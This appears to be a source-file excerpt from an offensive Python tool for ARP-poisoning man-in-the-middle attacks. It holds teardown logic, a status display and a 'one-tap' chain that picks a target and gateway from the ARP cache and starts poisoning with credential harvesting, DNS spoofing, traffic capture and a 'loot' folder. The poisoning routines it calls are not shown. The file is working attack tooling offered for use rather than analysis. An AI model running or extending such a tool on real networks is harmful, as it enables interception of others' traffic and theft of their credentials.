def _teardown(sess: Session, reason: str = "") -> None:
    """Single-entry rollback so a watchdog and an operator stop cannot race."""
    if not _TEARDOWN_LOCK.acquire(timeout=5):
        return
    try:
        _teardown_locked(sess, reason)
    finally:
        _TEARDOWN_LOCK.release()


def _teardown_locked(sess: Session, reason: str = "") -> None:
    if not sess.running and sess.ended:
        return
    sess.watchdog_stop.set()
    sess.capture_stop.set()
    for proc in sess.procs:
        try:
            proc.terminate()
        except Exception:
            pass
    deadline = time.monotonic() + 3
    for proc in sess.procs:
        try:
            remaining = max(0.1, deadline - time.monotonic())
            proc.wait(timeout=remaining)
        except Exception:
            try:
                proc.kill()
            except Exception:
                pass
    sess.procs = []
    sess.capture_proc = None
    guard = sess.capture_thread
    if guard is not None:
        guard.join(timeout=2)
        sess.capture_thread = None
    _stop_proc(sess.traffic_proc)
    sess.traffic_proc = None
    thread = sess.traffic_thread
    if thread is not None:
        thread.join(timeout=2)
        sess.traffic_thread = None
    sess.traffic = False
    for proc in sess.harvest_procs:
        _stop_proc(proc)
    sess.harvest_procs = []
    for worker in sess.harvest_threads:
        worker.join(timeout=2)
    sess.harvest_threads = []
    if sess.harvest_feed is not None:
        sess.harvest_feed.close()
    sess.harvest = False
    _stop_proc(sess.proto_proc)
    sess.proto_proc = None
    if sess.proto_thread is not None:
        sess.proto_thread.join(timeout=2)
        sess.proto_thread = None
    sess.protocol = False
    handle = sess.cred_handle
    sess.cred_handle = None
    if handle is not None:
        try:
            handle.flush()
            handle.close()
        except Exception:
            pass
    watchdog = sess.watchdog_thread
    if watchdog is not None and watchdog is not threading.current_thread():
        watchdog.join(timeout=2)
    sess.watchdog_thread = None
    _stop_proc(sess.dns_proc)
    sess.dns_proc = None
    if sess.dns_thread is not None:
        sess.dns_thread.join(timeout=2)
        sess.dns_thread = None
    if sess.dns_feed is not None:
        sess.dns_feed.close()
    sess.dns = False
    if sess.previous_forward in ("0", "1"):
        _write_forward(sess.previous_forward)
    sess.running = False
    sess.ended = time.monotonic()
    try:
        Path(sess.log_path).parent.joinpath("state.json").unlink()
    except OSError:
        pass
    handle = sess.log_handle
    if handle is not None:
        try:
            if reason:
                handle.write(f"# stopped: {reason}\n")
            handle.write(f"# stopped {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
            handle.flush()
            handle.close()
        except Exception:
            pass
        sess.log_handle = None


def stop() -> Session | None:
    with _LOCK:
        sess = _SESSION
        if sess is None:
            return None
        if sess.running:
            _teardown(sess, "operator stop")
        try:
            atexit.unregister(stop)
        except Exception:
            pass
        return sess


def status_lines(paths=None) -> list[str]:
    sess = _SESSION
    if sess is None:
        rows = ["# ARP MITM", "state      stopped",
                "No poisoned session is active.", ""]
    else:
        rows = [
            "# ARP MITM",
            f"state      {'running' if sess.running else 'stopped'}",
            f"interface  {sess.iface}",
            f"target     {sess.target_ip}  {sess.target_mac}",
            f"gateway    {sess.gateway_ip}  {sess.gateway_mac}",
            f"forward    {_read_forward()}",
            f"uptime     {_duration(sess.uptime)}",
        ]
        if sess.chain:
            alive = (sess.watchdog_thread is not None
                     and sess.watchdog_thread.is_alive())
            rows.append(f"chain      one-tap · watchdog "
                        f"{'on' if alive else 'off'}")
        if sess.capture_path:
            size = 0
            try:
                size = Path(sess.capture_path).stat().st_size
            except OSError:
                pass
            rows.append(f"capture    {sess.capture_path}")
            rows.append(f"size       {size} bytes")
            if sess.capture_capped:
                rows.append(
                    f"cap        reached · stopped at "
                    f"{CAPTURE_LIMIT_BYTES // (1024 * 1024)} MB")
        else:
            rows.append("capture    off")
        alive = [proc for proc in sess.procs if proc.poll() is None]
        rows.append(f"processes  {len(alive)}/{len(sess.procs)} alive")
        rows.append(f"log        {sess.log_path}")
        if sess.running and not alive:
            rows.append("!processes stopped unexpectedly")
        if sess.traffic:
            state = "live" if traffic_active() else (
                "stopped" if sess.running else "idle")
            rows.append(f"traffic    {state} · {sess.traffic_count} packets")
            if sess.traffic_filter:
                rows.append(f"filter     {sess.traffic_filter}")
            if sess.traffic_saved:
                rows.append(f"feed log   {sess.traffic_saved}")
        if sess.harvest:
            state = "live" if harvest_active() else (
                "stopped" if sess.running else "idle")
            rows.append(f"harvest    {state} · {harvest_total()} lines")
        if sess.protocol:
            state = "live" if protocol_active() else (
                "stopped" if sess.running else "idle")
            count = len(sess.proto_harvester.entries) if sess.proto_harvester else 0
            rows.append(f"protocol   {state} · {count} clean creds")
        if sess.cred_saved:
            rows.append(f"creds      {sess.cred_saved}")
        if sess.dns:
            rows.append(f"dns spoof  {_dns_summary(sess)}")
        rows.append("")
    rows += ["# tools"]
    for name, ok in available().items():
        rows.append(f"{name:<12} {'yes' if ok else 'missing'}")
    if paths is not None:
        rows += ["", "# loot", str(loot_dir(paths))]
    return rows


def default_iface() -> str:
    """The interface a one-tap chain should use."""
    rows = interfaces()
    for row in rows:
        if row.get("carrier") and row.get("default"):
            return row["name"]
    for row in rows:
        if row.get("carrier"):
            return row["name"]
    return rows[0]["name"] if rows else ""


def chain_defaults() -> dict:
    """Detect the interface, gateway and a first ARP neighbour for one tap.

    This never probes the network.  When the ARP cache is empty the target is
    blank and the screen asks the operator to run Discover hosts first.
    """
    iface = default_iface()
    gw = gateway(iface)
    own = str(interface(iface).get("ipv4", ""))
    rows = []
    if iface:
        rows = [row for row in neighbors(iface)
                if row["ip"] not in (gw, own)]
    target = rows[0]["ip"] if rows else ""
    info = interface(iface)
    return {
        "iface": iface,
        "gateway": gw,
        "target": target,
        "own": own,
        "cidr": info.get("cidr", ""),
        "neighbors": rows,
        "ready": bool(iface and gw and target),
    }


def start_chain(paths, iface: str = "", target: str = "", gateway: str = "",
                capture: bool = True, harvest: bool = True) -> Session:
    """One-tap poison with defaults and a watchdog for guaranteed cleanup.

    The chain never changes routes or iptables.  It only toggles
    ``ip_forward`` and starts the scoped sniffers, so rollback is the existing
    teardown: stop every process and restore the previous forwarding value.
    """
    defaults = chain_defaults()
    iface = iface or defaults["iface"]
    gateway = gateway or defaults["gateway"]
    target = target or defaults["target"]
    if not iface:
        raise MitmError("no interface with an IPv4 address")
    if not gateway:
        raise MitmError("no default gateway on " + iface)
    if not target:
        raise MitmError("no ARP neighbour to target; run Discover hosts first")
    session = start(paths, iface, target, gateway, capture=capture,
                    harvest=harvest, chain=True)
    return session


def _chain_watchdog(sess: Session) -> None:
    """Roll the chain back if a core process dies without an operator stop."""
    while not sess.watchdog_stop.wait(WATCHDOG_SECONDS):
        if not sess.running:
            return
        core = sess.procs[:2]
        if core and all(proc.poll() is None for proc in core):
            continue
        _log_line(sess, "# watchdog: a core process exited; rolling back")
        _teardown(sess, "watchdog: core process exited")
        return


def _duration(seconds: float) -> str:
    seconds = int(max(0, seconds))
    hours, rest = divmod(seconds, 3600)
    minutes, secs = divmod(rest, 60)
    if hours:
        return f"{hours}h {minutes:02d}m {secs:02d}s"
    if minutes:
        return f"{minutes}m {secs:02d}s"
    return f"{secs}s"


def log_tail(sess: Session, lines: int = 18) -> list[str]:
    try:
        text = Path(sess.log_path).read_text(encoding="utf-8", errors="replace")
    except OSError:
        return []
    return text.splitlines()[-max(1, lines):]


def loot_files(paths) -> list[Path]:
    root = loot_dir(paths)
    try:
        rows = [p for p in root.iterdir() if p.is_file()]
    except OSError:
        return []
    rows.sort(key=_mtime, reverse=True)
    return rows
